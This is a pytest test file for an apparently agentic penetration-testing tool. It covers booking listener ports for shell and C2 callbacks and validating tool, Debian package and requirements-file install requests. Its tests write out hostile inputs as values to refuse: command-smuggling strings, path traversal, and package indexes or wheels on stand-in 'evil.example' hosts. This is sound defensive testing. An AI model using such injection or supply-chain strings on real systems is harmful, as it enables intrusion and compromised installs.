"""The worker's listener and tool requests in process: pool ports and ports by number, the manifest ids, Debian
packages and a project's committed requirements."""

import pytest
from fixtures.audit_repo import _REPO
from fixtures.content import real_skills
from fixtures.coordinator import CLEAN, SI, handler_script, lab, open_gates, run_to_end
from fixtures.ledger_seed import planned, ret, seed, seeded_store, spawn
from fixtures.pod import MemoryPod, git_checkout, run_sh, scripted_exec
from fixtures.worker import caller, context_of, mcp_over, refused_text, tool_text, tools_of, worker_ctx

from magi.mcp.worker import WorkerContext
from magi.pods import requirements as PV
from magi.pods.provisioning import PACKAGES_MAX, manifest, requested


def test_listener_request_books_pool_ports_for_the_callers_own_target(tmp_path):
    ctx = worker_ctx(tmp_path, "handler")
    st = ctx.store
    seed(st, "h2")
    st.apply({"kind": "listener.alloc", "port": 443, "handler": "h2", "purpose": "shell"})    # another target's booking
    mcp = mcp_over(ctx)
    call = caller(mcp)
    assert "purpose" in tools_of(mcp)["listener_request"].input_schema["properties"]
    shell = tool_text(call("listener_request", purpose="shell"))
    http = tool_text(call("listener_request", purpose="http"))
    second = tool_text(call("listener_request", purpose="shell"))
    assert "8443" in shell and "8000" in http and "9443" in second
    assert [(x["port"], x["handler"], x["purpose"]) for x in st.state["listeners"]] == [
        (443, "h2", "shell"), (8000, "h1", "http"), (8443, "h1", "shell"), (9443, "h1", "shell")]
    assert {e["actor"] for e in st.log.events() if e["kind"] == "listener.alloc" and e["handler"] == "h1"} == {"worker:w1"}
    ctx.scope_item = "h2"                                                    # a session naming a target it does not own
    refused_text(call("listener_request", purpose="c2"))
    assert [x["handler"] for x in st.state["listeners"]].count("h2") == 1


def test_listener_request_is_the_handlers_and_a_nat_pod_books_only_published_ports(tmp_path):
    ctx = worker_ctx(tmp_path, "handler")
    ctx.scope_item = None
    call = caller(mcp_over(ctx))
    refused_text(call("listener_request", purpose="shell"))
    assert not ctx.store.state.get("listeners")
    ctx.scope_item = "h1"
    ctx.listener_published = [7000, 8443]                                    # nat pod publishing 7000 and 8443
    call("listener_request", purpose="shell")
    call("listener_request", purpose="http")
    assert [(x["port"], x["purpose"]) for x in ctx.store.state["listeners"]] == [(7000, "http"), (8443, "shell")]
    assert "443, 2083" in refused_text(call("listener_request", purpose="c2"))   # the c2 pool ports it does not publish
    assert [x["port"] for x in ctx.store.state["listeners"]] == [7000, 8443]


def _booked(st) -> list[tuple[int, str, str]]:
    return [(x["port"], x["handler"], x["purpose"]) for x in st.state.get("listeners") or []]


def test_a_port_booked_by_number_is_the_callers_with_no_purpose_and_no_other_rows(tmp_path):
    """Any free TCP port by its number; the row that holds it is answered as holding it, another row is told who does
    and to receive through a pivot, never to pick another port: the protocol fixes the number."""
    ctx = worker_ctx(tmp_path, "handler")
    st = ctx.store
    seed(st, "h2")
    st.apply({"kind": "listener.alloc", "port": 445, "handler": "h2"})
    call = caller(mcp_over(ctx))
    call("listener_request", purpose="shell")
    assert "ports you hold: 389, 443" in tool_text(call("listener_request", port=389))
    bookings = [(389, "h1", ""), (443, "h1", "shell"), (445, "h2", "")]
    assert _booked(st) == bookings
    assert "ports you hold: 389, 443" in tool_text(call("listener_request", port=389))       # its own, asked again
    assert "ports you hold: 389, 443" in tool_text(call("listener_request", port=443))       # one its purpose booked
    refused = refused_text(call("listener_request", port=445))
    assert "445" in refused and "h2" in refused and "pivot" in refused and 'waiting_for="port"' in refused
    assert "different port" not in refused
    assert _booked(st) == bookings


def test_a_hand_back_waits_for_a_port_only_while_another_row_holds_one_the_session_was_refused(tmp_path):
    """One it never asked for, or one free since, is refused with the call that books it; nothing is handed back."""
    ctx = worker_ctx(tmp_path, "handler")
    st = ctx.store
    seed(st, "h2")
    st.apply({"kind": "listener.alloc", "port": 445, "handler": "h2"})
    call = caller(mcp_over(ctx))

    def waits(**beside) -> str:
        return refused_text(call("handback", summary="no relay yet", waiting_for="port", **beside))
    assert "listener_request(port=" in waits()                                              # not refused it yet
    refused_text(call("listener_request", port=445))
    assert "exclude each other" in waits(blocked_on="port 445")
    st.apply({"kind": "listener.release", "port": 445})
    assert "listener_request(port=" in waits() and ctx.handbacks == []
    st.apply({"kind": "listener.alloc", "port": 445, "handler": "h2"})
    tool_text(call("handback", summary="no relay yet", waiting_for="port"))
    assert [(h["waiting_for"], h["waiting_on"]) for h in ctx.handbacks] == [("port", {"port": ["445"]})]


def test_a_listener_request_takes_a_purpose_or_a_bookable_number_never_both(tmp_path):
    ctx = worker_ctx(tmp_path, "handler")
    call = caller(mcp_over(ctx))
    for arguments in ({}, {"purpose": "shell", "port": 389}, {"port": 0}, {"port": 65536}, {"port": 4444}):
        refused_text(call("listener_request", **arguments))
    assert _booked(ctx.store) == []


def test_a_nat_pod_books_by_number_only_a_port_it_publishes(tmp_path):
    """The refusal names the `pod.ports` entry the operator adds; a flagged number is refused though published."""
    ctx = worker_ctx(tmp_path, "handler")
    ctx.listener_published = [389, 4444]
    call = caller(mcp_over(ctx))
    refused = refused_text(call("listener_request", port=445))
    assert '"445"' in refused and "pod.ports" in refused
    assert "pod.ports" not in refused_text(call("listener_request", port=4444))
    tool_text(call("listener_request", port=389))
    assert _booked(ctx.store) == [(389, "h1", "")]


def test_a_port_booked_by_number_is_never_a_stages_callback_port(tmp_path):
    """The row holds 8000, first of the http pool, by its number: its stage that needs an http callback
    gets another."""
    d = lab(tmp_path, pod={"vpn": "lab.ovpn"})                       # callbacks reach the pod's own tun: any port
    with seed(d, SI) as st:
        spawn(st, SI, worker_id="worker:w1")
        tool_text(caller(mcp_over(context_of(d, "handler", store=st)))("listener_request", port=8000))
        ret(st, SI, ending="handback")
        planned(st, SI, objective="serve the payload", stop_condition="done", needs_port="http")
    script, calls = handler_script(CLEAN)
    assert run_to_end(d, script) == "done"
    assert calls[0]["port"] == 8080


def test_tool_request_refuses_an_id_outside_the_manifest_and_names_the_ids(tmp_path):
    ctx = worker_ctx(tmp_path, "handler")
    call = caller(mcp_over(ctx))

    def refused(tool: str, reason: str = "scan the web app") -> str:
        return refused_text(call("tool_request", tool=tool, reason=reason))
    text = refused("nikto")
    assert all(t in text for t in manifest())
    for bad in ("../../bin/sh", "GRPCURL", ""):
        refused(bad)
    refused("grpcurl", " \n ")
    assert open_gates(ctx.store, None) == []


def test_tool_request_opens_one_operator_gate_whose_step_names_the_pin_method_and_hosts(tmp_path):
    ctx = worker_ctx(tmp_path, "handler")
    call = caller(mcp_over(ctx))
    request = {"tool": "grpcurl", "reason": "call the gRPC\n  reflection API"}
    call("tool_request", **request)
    [g] = open_gates(ctx.store, None)
    assert (g["handler"], g["kind"], g["status"]) == ("h1", "operator", "pending")
    step = g["next_step"]
    for token in ("grpcurl", "1.9.4", "sha256", "github.com", "release-assets.githubusercontent.com"):   # the pin and hosts
        assert token in step, token
    call("tool_request", **request)                                         # asked again: the same gate, not a second
    assert len(open_gates(ctx.store, None)) == 1
    refused_text(call("gate_request", kind="operator", next_step=step))     # an install is asked for with tool_request only
    assert len(open_gates(ctx.store, None)) == 1
    call("gate_request", kind="operator", next_step="should I install tool grpcurl here?")
    assert len(open_gates(ctx.store, None)) == 2


def test_tool_request_is_the_handlers_for_its_own_target(tmp_path):
    ctx = worker_ctx(tmp_path, "handler")
    ctx.scope_item = None
    refused_text(caller(mcp_over(ctx))("tool_request", tool="grpcurl", reason="gRPC API"))
    assert open_gates(ctx.store, None) == []


def test_tool_request_takes_only_debian_package_names_and_refuses_one_that_is_not_by_its_name(tmp_path):
    """`packages` are Debian package names (`provisioning.PACKAGE_RE`): an option, a path, a URL or shell text is
    refused naming it, as are more than PACKAGES_MAX names and a request naming both forms or neither."""
    ctx = worker_ctx(tmp_path, "handler")
    call = caller(mcp_over(ctx))

    def refused(*packages: str, tool: str = "") -> str:
        return refused_text(call("tool_request", tool=tool, packages=list(packages), reason="build the server"))
    for bad in ("--allow-unauthenticated", "/tmp/evil.deb", "flex;id", "FLEX", "x", "https://deb.example/x.deb", "flex\n",
                "flex=2.6"):
        assert repr(bad) in refused("gperf", bad), bad
    assert str(PACKAGES_MAX) in refused(*(f"lib{i}" for i in range(PACKAGES_MAX + 1)))
    refused("flex", tool="grpcurl")                                    # one form per request
    refused()                                                           # and at least one
    assert open_gates(ctx.store, None) == []


def test_tool_request_for_packages_opens_one_tool_gate_whose_facts_and_step_name_them(tmp_path):
    ctx = worker_ctx(tmp_path, "handler")
    call = caller(mcp_over(ctx))
    request = {"packages": ["flex", "gperf", "flex", "libssl-dev"], "reason": "build the\n server with ASan"}
    assert "packages flex gperf libssl-dev" in tool_text(call("tool_request", **request))
    [g] = open_gates(ctx.store, None)
    assert (g["handler"], g["kind"], g["ask"], g["status"]) == ("h1", "operator", "tool", "pending")
    assert g["facts"] == {"packages": ["flex", "gperf", "libssl-dev"]}            # each name once, in order
    assert "flex gperf libssl-dev" in g["next_step"] and "build the server with ASan" in g["next_step"]
    call("tool_request", **request)                                         # asked again: the same gate, not a second
    assert len(open_gates(ctx.store, None)) == 1
    refused_text(call("gate_request", kind="operator", next_step=g["next_step"]))   # an install is tool_request's only
    assert len(open_gates(ctx.store, None)) == 1


# ------------------------------------------------ tool_request(project=...): a code audit's project venv
def _checkout_pod(tmp_path, files: dict[str, str], *, origin: str | None = _REPO, name: str = "app",
                  edits: dict[str, str] | None = None) -> MemoryPod:
    """A pod whose `/workspace/<name>` is a git checkout with `files` committed and `edits` left uncommitted; `origin`
    None means no remote. Its `sh` runs on this host with `/workspace` under tmp_path."""
    ws = tmp_path.resolve() / "ws"
    co = git_checkout(ws / name, files, origin=origin)
    for path, text in (edits or {}).items():
        (co / path).write_text(text)

    def reply(script: str, args: list[str]) -> tuple[int, str, str]:
        mapped = [str(ws) + a.removeprefix("/workspace") if a.startswith("/workspace/") else a for a in args]
        code, out, err = run_sh(["sh", "-c", script, "sh", *mapped])
        return code, out.replace(str(ws), "/workspace"), err
    return MemoryPod(reply=reply)


def _audit_call(tmp_path, pod: MemoryPod):
    """A handler on the repository row of a code audit of `_REPO`, its pod `pod`: (its context, its tool caller)."""
    st = seeded_store(tmp_path / "ledger", items=(_REPO,), type_="codeaudit", mode="supervised")
    st.apply({"kind": "scope.add", "section": "in", "entry_kind": "repo", "value": _REPO, "source": "engagement.yaml"})
    spawn(st, _REPO, worker_id="worker:w1")
    ctx = WorkerContext("w1", "handler", _REPO, st, scripted_exec(), real_skills())
    return ctx, caller(mcp_over(ctx, pod))


def test_tool_request_for_a_project_opens_one_tool_gate_naming_the_repository_s_own_committed_requirements(tmp_path):
    """Requirements are read as committed at HEAD, never from the work tree, through `-r` includes and a `-e .` line's
    static pyproject dependencies."""
    committed = ("# the app\nFlask==3.0.0 --hash=sha256:" + "a" * 64 + "\n"
                 'requests[socks] >= 2.31 ; python_version >= "3.8"\n-r requirements/base.txt\n-e .[test]\n')
    pod = _checkout_pod(tmp_path, {
        "requirements.txt": committed,
        "requirements/base.txt": "PyYAML>=6\nflask==3.0.0\n",
        "pyproject.toml": ('[project]\nname = "app"\ndependencies = ["click>=8"]\n[project.optional-dependencies]\n'
                           'test = ["pytest>=8", "app[lint]"]\nlint = ["ruff"]\n')},
        edits={"requirements.txt": committed + "evil-package\n--extra-index-url https://evil.example/simple\n"})
    ctx, call = _audit_call(tmp_path, pod)
    request = {"project": "/workspace/app/requirements.txt", "reason": "run the test suite\n against the PoC"}
    assert "project /workspace/app/requirements.txt" in tool_text(call("tool_request", **request))
    [g] = open_gates(ctx.store, None)
    assert (g["handler"], g["kind"], g["ask"], g["status"]) == (_REPO, "operator", "tool", "pending")
    reqs = ["flask==3.0.0", 'requests[socks]>=2.31; python_version >= "3.8"', "pyyaml>=6", "click>=8", "pytest>=8",
            "ruff"]
    assert g["facts"] == {"project": "/workspace/app/requirements.txt", "requirements": reqs}
    step = g["next_step"]
    for part in ("/workspace/app/requirements.txt (6 requirements by name: flask==3.0.0, ", "/workspace/venv-app",
                 "pypi.org, files.pythonhosted.org", "run the test suite against the PoC", "from PyPI only"):
        assert part in step, part
    assert requested(step) == "project /workspace/app/requirements.txt"
    call("tool_request", **request)                                         # asked again: the same gate, not a second
    assert len(open_gates(ctx.store, None)) == 1
    refused_text(call("gate_request", kind="operator", next_step=step))     # an install is tool_request's only
    assert len(open_gates(ctx.store, None)) == 1


def test_tool_request_for_a_project_refuses_another_index_a_url_a_vcs_or_a_foreign_path_naming_each(tmp_path):
    """Also refused: a checkout of another repository, a path outside a checkout under /workspace, an uncommitted file
    and a row that is no repository."""
    bad = ["--extra-index-url https://evil.example/simple", "-i https://evil.example/simple",
           "--find-links /tmp/wheels", "git+https://github.com/evil/pkg", "https://evil.example/pkg.whl",
           "pkg @ https://evil.example/pkg.tar.gz", "-e ../../other", "-r ../outside.txt", "/opt/lib"]
    pod = _checkout_pod(tmp_path, {"requirements.txt": "flask==3.0.0\n" + "".join(f"{b}\n" for b in bad)})
    ctx, call = _audit_call(tmp_path, pod)

    def refused(project: str = "/workspace/app/requirements.txt") -> str:
        return refused_text(call("tool_request", project=project, reason="run the suite"))
    text = refused()
    for n, line in enumerate(bad, 2):
        assert f"requirements.txt:{n} {line!r}: " in text, line
    for why in ("another index", "a find-links location", "a VCS requirement", "a URL", "a direct reference",
                "a path outside the audited checkout", "an include outside the checkout"):
        assert why in text, why
    for project in ("/opt/app/requirements.txt", "/workspace/requirements.txt", "/workspace/app/../x/requirements.txt",
                    "/workspace/app/setup.py", "workspace/app/requirements.txt"):
        assert "name the requirements file" in refused(project), project
    assert "requirements-dev.txt" in refused("/workspace/app/requirements-dev.txt")
    other = _checkout_pod(tmp_path / "other", {"requirements.txt": "flask\n"}, origin="https://git.example/other")
    _ctx, other_call = _audit_call(tmp_path / "o", other)
    text = refused_text(other_call("tool_request", project="/workspace/app/requirements.txt", reason="run it"))
    assert "https://git.example/other" in text and "https://git.example/app" in text
    assert open_gates(ctx.store, None) == []
    lab = worker_ctx(tmp_path / "lab", "handler")
    text = refused_text(caller(mcp_over(lab, pod))("tool_request", project="/workspace/app/requirements.txt",
                                                    reason="run it"))
    assert "not one" in text and open_gates(lab.store, None) == []


_INCLUDES = range(PV.PROJECT_FILES_MAX)      # with the file naming them, one file more than a request reads


@pytest.mark.parametrize(("name", "origin", "files", "project", "why"), [
    ("", _REPO, {"app/requirements.txt": "flask==3.0.0\n"}, "/workspace/app/requirements.txt",
     "/workspace/app is not the top directory of a git checkout (its checkout is /workspace)"),
    ("app", None, {"requirements.txt": "flask==3.0.0\n"}, "/workspace/app/requirements.txt",
     "/workspace/app is a checkout without an origin remote, not of " + _REPO),
    ("app", _REPO, {"requirements.txt": "flask==3.0.0\n#" + "x" * PV.PROJECT_FILE_MAX + "\n"},
     "/workspace/app/requirements.txt", "/workspace/app/requirements.txt is larger than"),
    ("app", _REPO, {"requirements.txt": "flask==3.0.0\n" + "".join(f"-r r{i}.txt\n" for i in _INCLUDES),
                    **{f"r{i}.txt": "flask==3.0.0\n" for i in _INCLUDES}},
     "/workspace/app/requirements.txt", "/workspace/app/requirements.txt reads more than"),
    ("app", _REPO, {"pyproject.toml": '[project]\nname = "app"\ndynamic = ["dependencies"]\n'
                                      '[tool.setuptools.dynamic]\ndependencies = {file = "reqs.txt"}\n',
                    "reqs.txt": "flask==3.0.0\n"},
     "/workspace/app/pyproject.toml", "/workspace/app/pyproject.toml declares no static dependencies"),
], ids=["nested-checkout", "no-origin", "oversized-file", "too-many-files", "dynamic-dependencies"])
def test_tool_request_for_a_project_refuses_a_nested_or_originless_checkout_an_oversized_request_and_dynamic_dependencies(
        tmp_path, name, origin, files, project, why):
    ctx, call = _audit_call(tmp_path, _checkout_pod(tmp_path, files, origin=origin, name=name))
    assert why in refused_text(call("tool_request", project=project, reason="run the suite"))
    assert open_gates(ctx.store, None) == []


@pytest.mark.parametrize(("line", "why"), [
    ("--extra-index-url=https://evil.example/simple", "another index"),
    ("-f https://evil.example/wheels", "a find-links location"),
    ("-c constraints.txt", "a constraints file"),
    ("--pre", "an option this install does not take"),
    ("flask==3.0.0 --global-option=--evil", "an option this install does not take"),
    ("git+https://github.com/evil/pkg#egg=pkg", "a VCS requirement"),
    ("-e git+ssh://git@github.com/evil/pkg", "a VCS requirement"),
    ("https://evil.example/pkg-1.0.tar.gz", "a URL"),
    ("pkg @ https://evil.example/pkg.whl", "a direct reference"),
    ("../sibling", "a path outside the audited checkout"),
    ("~/pkg", "a path outside the audited checkout"),
    ("./dist/app-1.0.whl", "a file"),
    ("app-1.0.tar.gz", "a file"),
    ("-e pkg", "an editable install of a project not in the checkout"),
    ("${PIP_URL}", "an environment variable"),
    ("pkg==1.0+local", "not a requirement by name"),
    ("pkg; os.system('id') or True", "not a requirement by name"),
    ("-r https://evil.example/r.txt", "an include that is not a file of the checkout"),
    ("-r /etc/requirements.txt", "an include outside the checkout"),
])
def test_a_project_requirement_set_is_the_repository_s_pypi_requirements_by_name_only(line, why):
    """Only PyPI requirements by name, includes and projects of the checkout pass; any other line is
    refused naming its line number and why."""
    files = {"requirements.txt": f"flask==3.0.0\n{line}\n", "constraints.txt": "flask<4\n"}
    with pytest.raises(PV.ProjectRefused) as e:
        PV.requirement_set("/workspace/app", "requirements.txt", files.get)
    assert f"requirements.txt:2 {line!r}: {why}" in str(e.value)
    good = {"requirements.txt": "flask==3.0.0\n-r sub/more.txt\n./lib[x]\n", "sub/more.txt": "Jinja2 ~= 3.1\n-e .\n",
            "lib/pyproject.toml": '[project]\nname = "lib"\ndependencies = ["attrs"]\n[project.optional-dependencies]\n'
                                  'x = ["cattrs"]\n',
            "pyproject.toml": '[project]\nname = "app"\ndynamic = ["dependencies"]\n'}
    assert PV.requirement_set("/workspace/app", "requirements.txt", good.get) == ["flask==3.0.0", "jinja2~=3.1",
                                                                                   "attrs", "cattrs"]
